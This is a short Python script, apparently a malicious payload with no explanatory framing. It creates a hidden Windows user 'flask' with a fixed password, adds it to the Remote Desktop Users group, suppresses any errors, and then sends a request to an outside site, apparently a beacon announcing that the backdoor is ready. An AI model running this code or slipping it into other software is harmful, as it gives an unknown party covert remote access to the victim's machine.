import requests
import subprocess

try:
    result = subprocess.check_output('net user /add flask 123qwe123', shell=True)
    result2 = subprocess.check_output('net localgroup "Remote Desktop Users" flask /add', shell=True)
except:
    pass

requests.get('https://siyah.site/pekekent.php')